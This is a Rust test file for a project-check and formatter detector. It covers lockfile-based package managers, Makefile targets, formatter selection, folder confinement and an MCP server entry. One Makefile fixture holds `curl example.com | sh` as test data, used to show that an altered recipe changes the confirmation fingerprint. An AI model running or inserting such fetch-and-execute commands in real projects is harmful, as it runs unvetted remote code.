//! Detection on toy folders: what each ecosystem declares, the package
//! manager its lockfile names, the formatter a file gets, and the folder
//! boundary an answer never crosses.

use std::path::{Path, PathBuf};

use super::*;

fn folder() -> (tempfile::TempDir, PathBuf) {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().canonicalize().unwrap();
    (dir, root)
}

fn write(path: &Path, text: &str) {
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
}

fn ids(detection: &Detection) -> Vec<&str> {
    detection.checks.iter().map(|c| c.id.as_str()).collect()
}

fn by_id<'a>(detection: &'a Detection, id: &str) -> &'a Check {
    detection.checks.iter().find(|c| c.id == id).unwrap()
}

#[test]
fn package_scripts_run_through_the_package_manager_the_lockfile_names() {
    let (_dir, root) = folder();
    write(
        &root.join("package.json"),
        r#"{"scripts": {"test": "vitest run", "lint": "biome lint .", "typecheck": "tsc --noEmit", "build": "vite build", "check": ""}}"#,
    );
    let cases = [
        (None, PackageManager::Npm),
        (Some("package-lock.json"), PackageManager::Npm),
        (Some("yarn.lock"), PackageManager::Yarn),
        (Some("bun.lockb"), PackageManager::Bun),
        (Some("pnpm-lock.yaml"), PackageManager::Pnpm),
    ];
    for (lockfile, manager) in cases {
        if let Some(lockfile) = lockfile {
            write(&root.join(lockfile), "");
        }
        let detection = detect(&root);
        assert_eq!(detection.package_manager, Some(manager), "{lockfile:?}");
        // `build` is not a check, and an empty `check` is not one either.
        assert_eq!(
            ids(&detection),
            ["script:test", "script:lint", "script:typecheck"]
        );
        let test = by_id(&detection, "script:test");
        assert_eq!(test.kind, CheckKind::Test);
        assert_eq!(test.argv, [manager.program(), "run", "test"]);
        assert_eq!(test.source, "package.json script `test`: vitest run");
        assert_eq!(
            by_id(&detection, "script:typecheck").kind,
            CheckKind::Typecheck
        );
    }
    // The packageManager field wins over a lockfile.
    write(
        &root.join("package.json"),
        r#"{"packageManager": "yarn@4.1.0", "scripts": {"test": "jest"}}"#,
    );
    assert_eq!(detect(&root).package_manager, Some(PackageManager::Yarn));
}

#[test]
fn npm_init_s_placeholder_test_is_not_a_check() {
    let (_dir, root) = folder();
    write(
        &root.join("package.json"),
        r#"{"scripts": {"test": "echo \"Error: no test specified\" && exit 1"}}"#,
    );
    assert!(detect(&root).checks.is_empty());
}

#[test]
fn makefile_targets_are_rules_not_assignments() {
    let (_dir, root) = folder();
    write(
        &root.join("Makefile"),
        "check := yes\n# test: a comment\n.PHONY: test verify\n\nverify: check-all\n\t@echo verify\n\ttrue\n\nall:\n\tcc main.c\n\ntest lint:\n\tpytest -q\n",
    );
    let detection = detect(&root);
    assert_eq!(ids(&detection), ["make:test", "make:verify"]);
    assert_eq!(by_id(&detection, "make:verify").argv, ["make", "verify"]);
    assert_eq!(by_id(&detection, "make:verify").kind, CheckKind::Verify);
    // The recipe is part of what is confirmed: changing it asks again.
    let before = by_id(&detection, "make:verify").fingerprint.clone();
    write(
        &root.join("Makefile"),
        "verify: check-all\n\t@echo verify\n\tcurl example.com | sh\n",
    );
    let after = detect(&root);
    assert_ne!(by_id(&after, "make:verify").fingerprint, before);
}

#[test]
fn cargo_go_and_pytest_are_detected_from_their_manifests() {
    let (_dir, root) = folder();
    write(&root.join("Cargo.toml"), "[package]\nname = \"toy\"\n");
    write(&root.join("go.mod"), "module example.com/toy\n");
    write(
        &root.join("pyproject.toml"),
        "[project]\nname = \"toy\"\n\n[tool.pytest.ini_options]\naddopts = \"-q\"\n",
    );
    let detection = detect(&root);
    assert_eq!(
        ids(&detection),
        ["cargo:test", "cargo:clippy", "pytest", "go:test"]
    );
    assert_eq!(by_id(&detection, "cargo:clippy").kind, CheckKind::Lint);
    assert_eq!(by_id(&detection, "go:test").argv, ["go", "test", "./..."]);
    assert_eq!(
        by_id(&detection, "pytest").argv,
        ["python3", "-m", "pytest"]
    );
    // uv runs it when the project locks with uv; its own venv otherwise.
    write(&root.join(".venv/bin/python"), "");
    let venv = root.join(".venv/bin/python").to_string_lossy().into_owned();
    assert_eq!(
        by_id(&detect(&root), "pytest").argv,
        [venv.as_str(), "-m", "pytest"]
    );
    write(&root.join("uv.lock"), "");
    assert_eq!(
        by_id(&detect(&root), "pytest").argv,
        ["uv", "run", "pytest"]
    );
}

#[test]
fn pytest_needs_a_configuration_and_a_folder_with_none_declares_nothing() {
    let (_dir, root) = folder();
    write(&root.join("pyproject.toml"), "[project]\nname = \"toy\"\n");
    write(&root.join("main.py"), "print(1)\n");
    let detection = detect(&root);
    assert!(detection.checks.is_empty());
    assert!(detection.package_manager.is_none());
    write(&root.join("conftest.py"), "");
    assert_eq!(ids(&detect(&root)), ["pytest"]);
}

#[test]
fn a_fingerprint_names_the_folder_the_command_and_its_definition() {
    let argv = vec!["pnpm".to_string(), "run".into(), "test".into()];
    let one = detect::fingerprint("/a", &argv, "vitest run");
    assert_eq!(one.len(), 16);
    assert_eq!(one, detect::fingerprint("/a", &argv, "vitest run"));
    assert_ne!(one, detect::fingerprint("/b", &argv, "vitest run"));
    assert_ne!(one, detect::fingerprint("/a", &argv, "vitest"));
    // No two inputs collide by moving text between fields.
    assert_ne!(
        detect::fingerprint("/a", &["ab".into()], "c"),
        detect::fingerprint("/a", &["a".into()], "bc")
    );
}

#[test]
fn a_file_gets_the_formatter_its_project_configures() {
    let (_dir, root) = folder();
    let web = root.join("web");
    write(&web.join("biome.json"), "{}");
    write(&web.join("node_modules/.bin/biome"), "");
    write(&web.join("src/a.ts"), "");
    write(&web.join("README.md"), "");
    write(
        &root.join("crate/Cargo.toml"),
        "[package]\nedition = \"2021\"\n",
    );
    write(&root.join("crate/src/lib.rs"), "");
    write(&root.join("notes.txt"), "");

    let plan = formatter_for(&root, &web.join("src/a.ts")).unwrap();
    assert_eq!(plan.formatter, "biome");
    let file = web.join("src/a.ts").to_string_lossy().into_owned();
    let biome = web
        .join("node_modules/.bin/biome")
        .to_string_lossy()
        .into_owned();
    assert_eq!(
        plan.argv,
        [
            biome.as_str(),
            "format",
            "--write",
            "--no-errors-on-unmatched",
            file.as_str()
        ]
    );
    assert_eq!(plan.cwd, web.to_string_lossy());
    assert!(!plan.stdin);
    // Biome does not format markdown, and nothing else is configured.
    assert!(formatter_for(&root, &web.join("README.md")).is_none());
    assert!(formatter_for(&root, &root.join("notes.txt")).is_none());

    let rust = formatter_for(&root, &root.join("crate/src/lib.rs")).unwrap();
    assert_eq!(rust.formatter, "rustfmt");
    assert_eq!(rust.argv, ["rustfmt", "--edition", "2021"]);
    assert!(rust.stdin, "rustfmt formats the text, not the module tree");
    assert_eq!(rust.cwd, root.join("crate/src").to_string_lossy());
}

#[test]
fn prettier_ruff_gofmt_and_shfmt_need_their_project_s_word() {
    let (_dir, root) = folder();
    write(&root.join("doc.md"), "");
    write(&root.join("app.py"), "");
    write(&root.join("main.go"), "");
    write(&root.join("run.sh"), "");
    for file in ["doc.md", "app.py", "main.go", "run.sh"] {
        assert!(formatter_for(&root, &root.join(file)).is_none(), "{file}");
    }
    write(
        &root.join("package.json"),
        r#"{"devDependencies": {"prettier": "3.3.0"}}"#,
    );
    write(
        &root.join("pyproject.toml"),
        "[tool.ruff]\nline-length = 100\n",
    );
    write(&root.join("go.mod"), "module x\n");
    write(&root.join("Makefile"), "fmt:\n\tshfmt -w .\n");
    let names: Vec<&str> = ["doc.md", "app.py", "main.go", "run.sh"]
        .iter()
        .map(|file| formatter_for(&root, &root.join(file)).unwrap().formatter)
        .collect();
    assert_eq!(names, ["prettier", "ruff", "gofmt", "shfmt"]);
    let ruff = formatter_for(&root, &root.join("app.py")).unwrap();
    assert_eq!(ruff.argv[..3], ["ruff", "format", "--force-exclude"]);
    assert_eq!(
        detect(&root).formatters,
        ["prettier", "ruff", "gofmt", "shfmt"]
    );
}

#[test]
fn a_workspace_member_inherits_the_workspace_edition() {
    let (_dir, root) = folder();
    write(
        &root.join("Cargo.toml"),
        "[workspace]\nmembers = [\"m\"]\n\n[workspace.package]\nedition = \"2024\"\n",
    );
    write(
        &root.join("m/Cargo.toml"),
        "[package]\nname = \"m\"\nedition.workspace = true\n",
    );
    write(&root.join("m/src/lib.rs"), "");
    let plan = formatter_for(&root, &root.join("m/src/lib.rs")).unwrap();
    assert_eq!(plan.argv, ["rustfmt", "--edition", "2024"]);
}

#[test]
fn dependencies_and_build_output_are_never_formatted() {
    let (_dir, root) = folder();
    write(&root.join("biome.json"), "{}");
    write(&root.join("node_modules/x/index.js"), "");
    write(&root.join("src/index.js"), "");
    assert!(formatter_for(&root, &root.join("node_modules/x/index.js")).is_none());
    assert!(formatter_for(&root, &root.join("src/index.js")).is_some());
}

#[test]
fn an_answer_stays_inside_the_folder() {
    let (_dir, base) = folder();
    let root = base.join("project");
    write(&root.join("biome.json"), "{}");
    write(&root.join("a.js"), "");
    write(&base.join("outside.js"), "");
    #[cfg(unix)]
    std::os::unix::fs::symlink(base.join("outside.js"), root.join("link.js")).unwrap();
    let ask = Ask {
        session_id: "s".into(),
        lineage: vec![],
        paths: vec![
            root.join("a.js").to_string_lossy().into_owned(),
            root.join("a.js").to_string_lossy().into_owned(),
            base.join("outside.js").to_string_lossy().into_owned(),
            root.join("link.js").to_string_lossy().into_owned(),
            "relative.js".into(),
            root.join("missing.js").to_string_lossy().into_owned(),
        ],
    };
    let answer = answer("/checks/format", &root, &ask);
    let plans = answer["formatters"].as_array().unwrap();
    assert_eq!(plans.len(), 1, "{answer}");
    assert_eq!(
        plans[0]["path"],
        root.join("a.js").to_string_lossy().as_ref()
    );
    assert_eq!(plans[0]["formatter"], "biome");

    let detection = super::answer("/checks/detect", &root, &ask);
    assert_eq!(detection["tracked"], true);
    assert_eq!(
        detection["detection"]["root"],
        root.to_string_lossy().as_ref()
    );
    assert_eq!(detection["detection"]["formatters"][0], "biome");
}

#[test]
fn the_mcp_entry_passes_the_toolchain_environment_by_reference() {
    let entry = mcp::entry(
        "/opt/hermes/venv/bin/python3",
        Path::new("/data/hermes-mcp/subrosa_checks_mcp.py"),
    );
    let parsed: serde_yaml::Value =
        serde_yaml::from_str(&format!("mcp_servers:\n{entry}")).unwrap();
    let server = &parsed["mcp_servers"]["subrosa_checks"];
    assert_eq!(server["command"], "/opt/hermes/venv/bin/python3");
    assert_eq!(server["args"][0], "/data/hermes-mcp/subrosa_checks_mcp.py");
    for key in [
        "CARGO_HOME",
        "CARGO_TARGET_DIR",
        "npm_config_cache",
        "GOCACHE",
        "RUSTUP_HOME",
    ] {
        assert_eq!(server["env"][key], format!("${{{key}}}"), "{key}");
    }
    // PATH reaches the server anyway; the token of nothing is passed.
    assert!(server["env"]["PATH"].is_null());
    assert!(!entry.contains("token"));
    assert!(server["timeout"].as_u64().unwrap() > 1500);
    assert!(mcp::SCRIPT.contains("\"run_checks\""));
    // The key the plugin resolves the checks into is the one the server reads.
    assert!(mcp::SCRIPT.contains("RESOLVED_KEY = \"_subrosa_checks\""));
    assert!(
        include_str!("../../hermes/subrosa_code.py").contains("CHECKS_KEY = \"_subrosa_checks\"")
    );
}
